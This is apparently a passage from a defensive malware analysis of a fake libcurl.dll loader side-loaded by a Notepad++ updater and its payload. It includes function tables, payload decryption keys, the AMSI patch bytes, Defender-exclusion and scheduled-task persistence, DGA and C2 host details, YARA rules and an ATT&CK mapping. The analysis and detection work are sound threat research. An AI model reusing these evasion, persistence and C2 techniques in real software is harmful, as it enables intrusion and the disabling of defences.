| `0x180010240` | `FUN_180010240` | `BuildPayload` | `FUN_18000F850` | `VirtualAlloc(0, 0xC0000, 0x3000, 4)`; four de-interleave + `FUN_180AD5000(cipher_id, dst, src, size, key, iv)`; destination offsets `0`, `0x2A230`, `0x544F2`, `0x7E789`; zero `0x8000` at the base |
| `0x180010420` | `FUN_180010420` | `WritePayloadToDisk` | `FUN_18000F850` | `CreateFileW(0x40000000)`; `WriteFile` in `0x8000` chunks; total `0xA8A00`; close |
| `0x18000FB40` | `FUN_18000fb40` | `GenerateRandomExeName` | `FUN_18000F850` | Eight characters from `0-9A-Za-z`, then `.exe`; directory from `GetTempPathW` |
| `0x180010990` | `FUN_180010990` | `LaunchDroppedFile` | `FUN_18000F850` | `ShellExecuteEx`, four attempts |
| `0x180011250` | `FUN_180011250` | `ResolvePackedApis` | DllMain | Resolves `VirtualProtect`, `LoadLibraryA`, `GetProcAddress`, `VirtualAlloc`, `VirtualFree`, `HeapAlloc`, `HeapFree`, `GetProcessHeap`, `LocalAlloc`, `LocalFree`, `GetTempPathW`, `GetTickCount`, `lstrcpyW`, `lstrcatW`, `lstrlenW`, `CreateFileW`, `WriteFile`, `CloseHandle`, `CreateProcessW`, `CreateProcessA`, `WaitForSingleObject`, `Sleep`, `CreateThread` |
| `0x180011160` | `FUN_180011160` | `DeinterleaveSegment` | BuildPayload | Keep/skip variants per segment |
| `0x180AD5000` | `FUN_180ad5000` | `CipherDispatcher` | BuildPayload | Selects AES-128-CTR, ChaCha20, SipHash-2-4 or custom ARX by ID |

The four exports behave as a small state machine: `curl_easy_init` allocates `0x60` bytes with `VirtualAlloc` and sets sentinel fields `0x623DDB1D` and `1`; `curl_easy_setopt` XORs the option into the sentinel; `curl_easy_perform` returns 0 only when a state bit is set; `curl_easy_cleanup` clears `0x40` bytes. The other 50 exports are no-op, return-input or fake-string stubs. The updater's first `curl_easy_init` is enough to arm the loader; the download path then calls the remaining three.

Segment crypto (verified by rebuilding the payload byte-for-byte):

| Segment | Offset in `0xAD5000` | Length | De-interleave | Cipher | Key / parameter |
|---|---|---|---|---|---|
| 1 | `0x24B50` | `0x2A230` | keep 2, skip `0x1A` | AES-128-CTR | key `8c5bb73092aa61c756302311e737fd94`, nonce `43101ec576609a29ce380506` |
| 2 | `0x272A10` | `0x2A2C2` | keep 3, skip `0x34` | ChaCha20 | key `c3260851606d71bb578f81c6259c6a6d8259901d99afa2741f1acc0833968c6f`, nonce `e7fc5036832dd134f9bd3067` |
| 3 | `0x577CF0` | `0x2A297` | keep 2, skip `0x25` | SipHash-2-4 stream | key `1f2a78fb8ff36259ce86d9dd0ecaf60e`, seed `6a37af2cb720b42a` |
| 4 | `0x8ADFA0` | `0x2A277` | keep 3, skip `0x24` | custom ARX | key `c9da0aa9b743596f83a2b898812c74a1`, parameter `92ee7ff32396376f000000c9` |

The written size is the exact sum `0xA8A00`; no overlay is added. The rebuild is deterministic and produced SHA-256 `96e95d05c43b5ea43414deec8ab83d7d78931caadaeb647b462f05bd5398df49`.

### zVA8hU59.exe (payload stage)

Functions grouped by stage (addresses and assigned names; caller/callee evidence is in the per-binary notes):

**Startup and anti-analysis**

| Address | Assigned name | Callers | Actions |
|---|---|---|---|
| `0x140087D70` | `entry` | CRT | Flattened dispatcher; anti-analysis gate, mutex, config init, user32 resolution, AMSI patch, persistence, self-copy, three worker threads |
| `0x1400046D0` | `AntiAnalysisGate` | entry | Sleep, display mode, VM modules/devices/CPUID/GPU/CPU brand |
| `0x140001500` | `CheckDisplayMode` | gate | Loads `user32`, `EnumDisplaySettingsW(NULL, 0xFFFFFFFF, ...)`, threshold `0x32` |
| `0x140001660` | `CheckVmDrivers` | gate | 21 `GetModuleHandleA` checks |
| `0x140001EE0` | `CheckVmDevicePaths` | gate | Three device paths |
| `0x140003190` | `CheckHypervisorCpuid` | gate | CPUID hypervisor bit and vendor strings |
| `0x140003A50` | `CheckGpuAdapters` | gate | `d3d9` adapter enumeration |
| `0x140004510` | `CheckCpuBrand` | gate | CPUID brand `Broadwell` / `G6900` |
| `0x1400048D0` | `TimingWatchdog` | entry thread | `QueryPerformanceFrequency`/`Counter`, `ExitProcess` path |
| `0x140010F30` | `DebugObjectWatchdog` | entry thread | `Sleep(2000)` then `FUN_140010E90` |
| `0x140010E90` | `CheckDebugObject` | watchdog | `NtQueryInformationProcess(..., 0x1E, ...)` |
| `0x140051500` | `PatchAmsiOpenSession` | entry | `amsi.dll!AmsiOpenSession` → `48 31 C0` |
| `0x140064100` | `DecryptAmsiNameOnly` | none | Unreferenced duplicate of the AMSI name decryption |
| `0x140004710` | `ForceBugcheck` | none | `RtlAdjustPrivilege(1, ...)`, `NtRaiseHardError(0xC0000420, ..., 6, ...)` |

**Configuration, self-copy, persistence**

| Address | Assigned name | Callers | Actions |
|---|---|---|---|
| `0x140001000` | `InitConfigStrings` | entry | Calls 13 wrappers; pointers into the TLS plaintext block |
| `0x140099400` | `SelfCopyAndRelaunch` | entry | `CompareStringOrdinal`, delete, create directory, `CopyFileW`, `CreateProcessW`, `ExitProcess` |
| `0x14009E0F0` | `CreateParentDirectory` | self-copy | Recursive directory creation |
| `0x140076110` | `InstallScheduledTasks` | entry | Four task definitions through COM |
| `0x140064150` | `RegisterTask` | persistence | Task Scheduler registration |
| `0x14006D0D0` | `SetTaskTrigger` | persistence | Logon trigger and delay |
| `0x14006CBB0` | `IsAdmin` | dispatcher | `CheckTokenMembership` with the Administrators alias SID |

**Network and tasking**

| Address | Assigned name | Callers | Actions |
|---|---|---|---|
| `0x140087A10` | `BuildDomainCandidates` | dispatcher | Six binary choices of `lav`/`ini` plus `.duckdns.org` |
| `0x140087110` | `ConnectCandidates` | dispatcher | `getaddrinfo`, `connect` on port 406, sleep 200 ms |
| `0x140076480` | `WebSocketCheckIn` | dispatcher | Upgrade request, `checkserver;` frame, reply check |
| `0x1400769D0` | `GenerateSessionToken` | check-in | 16 characters from tick count, `RDTSC`, sleep and time |
| `0x140076AC0` | `BuildCheckInMessage` | check-in | Prefix + machine ID + token |
| `0x14009DCA0` | `VolumeSerialId` | check-in/tasking | `GetVolumeInformationA("C:\\")`, 8 characters `0-9A-P` |
| `0x14001F3B0` | `TaskDispatcher` | `FUN_14001FDC0` | Parses `;`-delimited tasks; creation or termination |
| `0x14001CDE0` | `HttpDownloadTask` | tasking | `moooooooooooops.cv:408`, chunk cap `0x300000` |
| `0x14001E990` | `ReassembleChunks` | tasking | Concatenates `HKCU\Software\WinRAR\Libs` values |
| `0x14001DB80` | `DeleteChunks` | tasking | Removes staging values |
| `0x14001FDC0` | `TaskMessageWrapper` | none | Decrypts a prefix and calls the dispatcher |
| `0x14009E570` | `DecryptProtocolToken` | several | AES-derived routine; nine keyword ciphertexts |
| `0x140016250` | `EnumerateAvProducts` | none | WMI `ROOT\SecurityCenter2`, `AntiVirusProduct`/`AntiSpywareProduct` |

**Injection**

| Address | Assigned name | Callers | Actions |
|---|---|---|---|
| `0x14001F170` | `SpawnInjectionTarget` | tasking | `cmd.exe` suspended, `ResumeThread`, sleep 500 ms |
| `0x14001C350` / `0x14001C390` | `InjectImage` | tasking | Orchestrates mapping, stub, thread |
| `0x14009DA40` | `ValidatePe` | injector | DOS/NT signatures, magic, section count |
| `0x14009DB30` | `WriteSections` | injector | Writes each section |
| `0x14001BEF0` | `ReflectiveLoaderStub` | injector | Relocations, imports, TLS callbacks, entry, base store |

String and config decoding: the 13 configuration strings use `out[i] = ROR8(in[i], (i % 7) + 1) ^ ((13*i - 0x58) & 0xFF)`; for wide strings the low byte of each UTF-16 unit is transformed and written back as a 16-bit character. The same transform produced the mutex, drop path, C2 host, DGA suffix and VM strings quoted above. The protocol-token cipher uses the AES S-box at `0x1400A3E70` and a 160-byte round-key table at `0x1400A4930` with 8-byte per-key parameters from `0x1400C40C8`–`0x1400C4108`; it was not inverted, so the nine keyword plaintexts are not asserted.

YARA-relevant features:

- `libcurl.dll`: section name `odcfpvac`, no import directory while exporting 54 curl names, forged overlay certificate of length 360, version strings `Alpine Ski House` and `icohlp.dll`.
- payload: section `.strenc` of size `0x128`, KERNEL32-only import table, version strings `Windows System Component`, `System Configuration Utility`, `svchost.exe`, no overlay.
- `Setup.exe`: legitimate Notepad++ WinGup; detection should target the sibling DLL rather than the updater.

## Detection

- **File:** Alert on a `libcurl.dll` (or any DLL named after an updater import) beside `gup.exe`/`Setup.exe` when the DLL has no import directory, an `odcfpvac` section, or an overlay certificate that fails ASN.1 parsing. Alert on executables in `%TEMP%` with section `.strenc`, KERNEL32-only imports and Microsoft-lookalike version strings. The two observed payload names are random; name-based detection alone is insufficient.
- **Registry:** Monitor writes to `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths` for `C:\ProgramData`, `C:\ProgramData\Windows\Microsoft`, `C:\ProgramData\Microsoft\Windows` or `%TEMP%`, especially when the writer is PowerShell already excluded by policy. Monitor creation of `HKCU\Software\WinRAR\Libs` values in environments without WinRAR.
- **Process:** `Setup.exe` spawning `powershell.exe` with `Add-MpPreference -ExclusionPath` and `cmd.exe /C gpupdate /force`; a `gup.exe`-derived process starting a `%TEMP%` executable; `cmd.exe` created suspended with a remote thread; scheduled tasks named `SvcRestartTaskWindowsLogins`, `ProgramDataUpdate`, `ScheduledDef`, `MicrosoftUpdaterMachineCore` under the four folders listed above.
- **Network:** Outbound TCP 406/408 from an updater or a ProgramData `RuntimeBroker.exe`; DNS queries for 64-character concatenations of `lav`/`ini` under `.duckdns.org`; HTTP `GET /task/...` with `Connection: close`; a WebSocket upgrade that reuses the public sample key `dGhlIHNhbXBsZSBub25jZQ==`.

```yara
rule GTAVI_Libcurl_Impersonation
{
    meta:
        description = "Replaced libcurl.dll with odcfpvac loader section and forged certificate"
        author = "Y2GX64"
        date = "2026-12-09"
    strings:
        $sec = "odcfpvac" ascii
        $v1  = "Alpine Ski House" ascii wide
        $v2  = "icohlp.dll" ascii wide
        $v3  = "Workspace helper binary" ascii wide
        $e1  = "curl_easy_perform" ascii
    condition:
        uint16(0) == 0x5A4D and filesize < 20MB and
        $sec and $e1 and 2 of ($v1, $v2, $v3)
}

rule GTAVI_Payload_Stage
{
    meta:
        description = "Rebuilt payload with .strenc section and Microsoft-lookalike version data"
        author = "Y2GX64"
        date = "2026-12-09"
    strings:
        $sec = ".strenc" ascii
        $v1  = "Windows System Component" ascii wide
        $v2  = "System Configuration Utility" ascii wide
        $v3  = "svchost.exe" ascii wide
        $v4  = "Microsoft Windows" ascii wide
    condition:
        uint16(0) == 0x5A4D and filesize < 2MB and
        $sec and 3 of ($v1, $v2, $v3, $v4)
}
```

Both rules use only byte strings present in the files analysed; the payload mutex, host and protocol strings are stored encrypted, so they are not suitable as YARA strings.

## MITRE ATT&CK

| Tactic | Technique | Evidence | Source |
|---|---|---|---|
| Resource Development | T1587.001 Develop Capabilities: Malware | Rebuilt payload and loader with custom ciphers | Analyst |
| Initial Access | T1574.002 Hijack Execution Flow: DLL Side-Loading | `Setup.exe` imports four `curl_easy_*` functions from the adjacent replaced `libcurl.dll` | Sandbox matrix (DLL Hijacking) and analyst |
| Execution | T1059.001 Command and Scripting Interpreter: PowerShell | Two `Add-MpPreference` commands | Sandbox matrix |
| Execution | T1059.003 Command and Scripting Interpreter: Windows Command Shell | `cmd.exe /C gpupdate /force`; injection targets `cmd.exe` | Sandbox matrix (partly) and analyst |
| Defense Evasion | T1027.002 Obfuscated Files or Information: Software Packing | `odcfpvac` de-interleave and four-cipher payload build; encrypted strings and tokens | Analyst |
| Defense Evasion | T1562.001 Impair Defenses: Disable or Modify Tools | Defender path exclusions; AMSI `AmsiOpenSession` patch | Sandbox matrix (Defender exclusions) and analyst |
| Defense Evasion | T1497.001 Virtualization/Sandbox Evasion: System Checks | VM drivers, devices, CPUID, GPU and CPU brand checks | Sandbox matrix (VirtualBox check) and analyst |
| Defense Evasion | T1497.003 Virtualization/Sandbox Evasion: Time Based Evasion | Performance-counter timing thread; `Sleep` delays | Analyst |
| Defense Evasion | T1622 Debugger Evasion | `ProcessDebugObjectHandle` query thread | Analyst |
| Defense Evasion | T1055 Process Injection | Reflective injection into suspended `cmd.exe` | Analyst |
| Defense Evasion | T1548.002 Abuse Elevation Control Mechanism: Bypass User Account Control | `ICMLuaUtil` moniker code with no static caller | Analyst |
| Persistence | T1053.005 Scheduled Task/Job: Scheduled Task | Four task definitions under Microsoft folders | Sandbox matrix (Task Scheduler COM tag) and analyst |
| Discovery | T1057 Process Discovery | Process lookup by name in the termination path | Sandbox matrix (EnumeratesProcesses) |
| Discovery | T1518.001 Software Discovery: Security Software Discovery | WMI `AntiVirusProduct`/`AntiSpywareProduct` query with no caller | Analyst |
| Command and Control | T1071.001 Application Layer Protocol: Web Protocols | WebSocket check-in; HTTP task download | Analyst |
| Command and Control | T1568.002 Dynamic Resolution: Domain Generation Algorithms | 64 `lav`/`ini` labels under `.duckdns.org` | Analyst |
| Command and Control | T1571 Non-Standard Port | TCP 406 for check-in, TCP 408 for HTTP | Analyst |
| Exfiltration | T1041 Exfiltration Over C2 Channel | Task reporting over the WebSocket connection (`task_done` style message) | Analyst |
| Impact | T1529 System Shutdown/Reboot | `NtRaiseHardError(0xC0000420, ..., 6, ...)` with no caller | Analyst |

Deliberately not tagged: T1105 Ingress Tool Transfer (the file transfer is implemented, but no transfer was observed); T1489 Service Stop and T1562.001 variants for process termination (the termination routine exists, but no target was observed); T1112 Modify Registry (the `WinRAR\Libs` staging path is code-only); T1071.001 is mapped for both WebSocket and HTTP because both are implemented in the same C2 module.

## Confidence and limits

**Observed.** The signed `Setup.exe`, the replaced `libcurl.dll`, the three commands, the four Defender exclusions, the four payload drop names/hashes, the payload process, and the absence of C2, DGA resolution and task creation in the supplied captures.

**From the code only.** The loader's section decryption and four-cipher payload build; the 690,688-byte payload match; the AMSI patch; the four scheduled tasks; the self-copy path; the 64-name DGA; the WebSocket check-in and `checkserver;` message; the HTTP download and registry chunk staging; the reflective injection chain; the process-termination and bugcheck routines; the `ICMLuaUtil` elevation code.

**Inferred.** The nine protocol keyword plaintexts are inferred from their lengths and parser positions, not decrypted. The purpose of `8063822655` and `1.0.0` is not established. The `Setup.exe` certificate was parsed but its signature was not cryptographically verified.

**Not established.** Why the sandbox attributed `WriteProcessMemory` chains to `Setup.exe` and why it tagged `SetWindowsHookEx`, `SeDebugPrivilege` and, in the Windows 11 run, Task Scheduler COM without matching task names. Whether the elevation, bugcheck, WMI AV enumeration and duplicate AMSI routines are reached by an indirect path. Whether the C2 was simply unreachable in the sandbox or the check-in failed before any packet was sent. The library and import names resolved by `FUN_140015460`, `FUN_1400A0360` and `FUN_1400A0610` were not recovered individually.

Not analysed: the binary content of `Logfile.PML` (string scan only), the custom `REGSOTHIV2` hive snapshots (name counts only; the format could not be parsed), and the injected image that the C2 would deliver (not present in any artifact).

## References

- Microsoft, "Malware naming": https://learn.microsoft.com/en-us/microsoft-365/security/intelligence/malware-naming
- MITRE ATT&CK: https://attack.mitre.org
- RFC 6455, "The WebSocket Protocol": https://www.rfc-editor.org/rfc/rfc6455
- DuckDNS: https://www.duckdns.org
- Ghidra: https://ghidra-sre.org
